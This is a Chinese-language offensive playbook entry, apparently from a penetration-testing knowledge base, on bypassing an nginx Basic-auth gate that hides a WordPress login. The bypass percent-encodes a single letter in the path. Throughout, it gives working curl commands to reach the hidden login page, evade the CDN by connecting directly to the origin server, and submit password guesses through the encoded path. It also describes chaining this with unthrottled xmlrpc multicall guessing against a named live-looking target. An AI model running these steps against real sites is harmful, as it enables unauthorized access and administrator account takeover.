# WordPress：`Basic realm="Restricted Site"` 门按原始 URI 字面匹配 → 单字母百分号编码即绕过

> 适用：WordPress 站对 `/wp-login.php`、`/wp-admin/*` 返回
> **401 + `WWW-Authenticate: Basic realm="Restricted Site"`**（body: `This Site is Restricted. Please contact the administrator for access.`）
> ——运营方的意图是"把登录入口整体藏起来"。
> 实测：该门**按原始（尚未解码的）URI 字符串匹配**，只要路径里有一个字母写成百分号编码，
> 门就匹配不上，而后端解码映射阶段照常命中真实文件。
> 结论：单字符编码即可 401 → 200 拿到完整 WP 登录页；wp-admin 同理 401 → 302 登录页。

## 0) 前置

- 目标是 WordPress，443 可达，**无需任何凭据**。
- 源站可达。若被 CDN 按主机名封锁 / 本机有系统代理，必须：
  `curl --noproxy '*'`，必要时 `--resolve <HOST>:443:<ORIGIN_IP>` 直连源站
  （别名子域同源直连手法见同目标 kb 14982）。
- 有登录名更好（`/wp-json/wp/v2/users` 或 `?author=N` 匿名枚举），但不是绕过成立的必要条件。

## 1) 三态对照（必做，别跳过）

```bash
T='https://<BLOG_HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
R='--resolve <BLOG_HOST>:443:<ORIGIN_IP>'   # 能直连源站时强烈建议

# A. 基线：门确实在
curl -sk --noproxy '*' -A "$UA" $R -D - "$T/wp-login.php" -o /dev/null
# HTTP/1.1 401 Unauthorized
# Server: nginx
# WWW-Authenticate: Basic realm="Restricted Site"
# [code=401 size=2634]

# B. 绕过一：把上一步路径里的 l 编码（%6c）
curl -sk --noproxy '*' -A "$UA" $R -D - "$T/wp-%6cogin.php" -o /tmp/l.html -w '[code=%{http_code} size=%{size_download}]\n'
# HTTP/1.1 200 OK    [code=200 size=7945]
grep -o '<title>[^<]*</title>' /tmp/l.html
# <title>Log In &lsaquo; BTCC wiki &#8212; WordPress</title>

# C. 绕过二：把首字母 w 编码（%77）
curl -sk --noproxy '*' -A "$UA" $R -o /dev/null -w '[code=%{http_code} size=%{size_download}]\n' "$T/%77p-login.php"
# [code=200 size=7945]

# D. 绕过三：wp-admin 目录首字母编码（a → %61）
curl -sk --noproxy '*' -A "$UA" $R -D - -o /dev/null "$T/wp-%61dmin/plugins.php" | head -12
# HTTP/1.1 302 Found
# X-Redirect-By: WordPress
# Location: https://<BLOG_HOST>/wp-login.php?redirect_to=https%3A%2F%2F<BLOG_HOST>%2Fwp-%2561dmin%2Fplugins.php&reauth=1
```

实测汇总（来源目标，直连源站）：

| 路径 | 状态 | 大小 | 说明 |
|---|---|---|---|
| `/wp-login.php` | **401** | 2634B | `Basic realm="Restricted Site"`，门在 |
| `/wp-%6cogin.php` | **200** | 7945B | WP 登录页（含 `form action=.../wp-login.php`、`log`/`pwd`） |
| `/%77p-login.php` | **200** | 7945B | 同上，换一个字母编码同样成立 |
| `/wp-%61dmin/` `.../plugins.php` | **302** | — | 跳登录页而非 401，目录门也被绕过 |

**判据**：401 基线成立 + 编码路径返回 200 且 body 是 WordPress 登录页（`<title>Log In ...`、
`Set-Cookie: wordpress_test_cookie`、form 内 `log`/`pwd`）⇒ 绕过成立。
若编码路径返回 401 ⇒ 该站的门是按解码后的 URI 匹配的（或前置 WAF 归一化），本条不成立。
若编码路径 404 ⇒ 服务器未解码（极少见）或路径被打回，换别的字母/换 `%2e` 试。

## 2) 为什么成立（机理）

- 门（nginx + Basic）用的是**原始 request_uri 的字面匹配**（`location = /wp-login.php`、
  `map $request_uri` 或类似的字符串比较），它看到的还是 `\wp-%6cogin.php`。
- 请求进到文件映射阶段时 URL 已被解码成 `wp-login.php`，静态/脚本文件照常命中。
- 于是"保护规则"和"实际文件"看的不是同一个字符串 —— 经典的
  **normalization/decoding order mismatch**，与 WAF 用 `%2f`、`%2e` 绕字面规则同理。
- 注意：本条目**不**依赖伪造源 IP 头（`X-Forwarded-For`/`CF-Connecting-IP` 等实测无效），
  纯粹是 URI 字符串层面的差异。

## 3) 拿到登录面之后：POST 也必须走编码路径（最容易翻车的点）

登录页 HTML 里的 `form action` 写的是**被门保护的原始路径** `https://<HOST>/wp-login.php`。
照着表单直接重放 → 仍然 401。正确做法：

```bash
# ① 先 GET 编码路径拿测试 Cookie（否则 WP 报 cookie 错误，不进入口令校验）
curl -sk --noproxy '*' -A "$UA" $R -c /tmp/wpc.txt -o /dev/null "$T/wp-%6cogin.php"
# Set-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; secure; HttpOnly

# ② POST 到编码路径（不是 /wp-login.php）
curl -sk --noproxy '*' -A "$UA" $R -b /tmp/wpc.txt \
  --data 'log=<USER>&pwd=<CANDIDATE>&wp-submit=Log+In&redirect_to=https%3A%2F%2F<HOST>%2Fwp-admin%2F&testcookie=1' \
  "$T/wp-%6cogin.php" -w '\n[code=%{http_code} size=%{size_download}]\n'
# 错误口令：HTTP/1.1 200 / 8360B，body 含 id="login_error" 与 "incorrect"
```

对照（本条目必做的负控）：

```bash
curl -sk --noproxy '*' -A "$UA" $R -o /dev/null -w '[%{http_code} %{size_download}]\n' \
  -X POST --data 'log=x&pwd=y&testcookie=1' "$T/wp-login.php"
# [401 2634]   ← 原始路径 POST 仍被门拦，证明"编码"是必要条件
```

判定：POST 编码路径返回 200 且出现 `login_error` = 进入真实口令校验；
出现 `302 → /wp-admin/` 且 `Set-Cookie: wordpress_logged_in_*` = **口令命中，立即停手**。

## 4) 与"门覆盖不全"路线的分工（同目标 kb 14986 的边界与修正）

- kb 14986 打的是**门没盖到的地方**（`/xmlrpc.php` 200、`/wp-json` 200），
  并写有"8 种伪造源 IP 头 + 6 种路径变体全 401 ⇒ 门不可轻易绕过"。
  **本条是对该结论的补充/修正**：那 6 种变体应属 `/./`、`//`、大小写、末尾斜杠一类，
  **没有覆盖"对路径字母做百分号编码"**。实测下这一类必破。
- 两条可串联：先用本条拿到登录页确认账号存在性/表单字段，再用 kb 14986 的
  `system.multicall` 做零限速、单请求多组口令校验（本目标 262 次尝试无 429/无锁定）。
- 若 `/xmlrpc.php` 被禁，本条就是**唯一**的在线口令校验入口 —— 价值更高。

## 5) 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 编码路径仍 401 | 门按**解码后** URI 匹配（或前置 WAF/SLB 先做归一化）；换别的编码位（目录名、扩展名前）再试，仍 401 则本条放弃 |
| 编码路径 301/308 跳回原始路径 | 前置做了规范化重定向，重定向后的请求又落回门内；试 `--path-as-is` + 直接发编码路径且不跟随 `-L` |
| 200 但 body 是首页/挑战页 | 流量被代理或 CDN 改写：必须 `--noproxy '*'`，必要时 `--resolve` 直连源站；带 `%` 的 URL 尤其容易被中间层重写 |
| 200 但 `<title>` 不是 WordPress 登录页 | 该站自定义了登录页或被安全插件接管；按实际 body 判定，别硬套 |
| POST 编码路径返回 200 但反复报 cookie 错 | 没先 GET 拿 `wordpress_test_cookie`，或 `testcookie=1` 缺失 |
| 照抄 form action 直接 POST → 401 | 表单默认指向被门保护的原始路径，必须手动改成编码路径（见 §3） |
| 出现 429 / 锁定 | 该站有口令节流，按实际降速；本条只保证"能到达登录面"，不保证无限速 |

## 6) 定级

访问控制被完整旁路，匿名即拿到可提交口令的登录面，且有 302 证据表明 wp-admin 亦在其后。
单独看是 **high 级访问控制绕过**（"专门用于隐藏登录入口"的控制层失效）；
若同时确认 xmlrpc/登录表单零限速（kb 14986），实际风险升级为可无上限在线猜解管理员口令。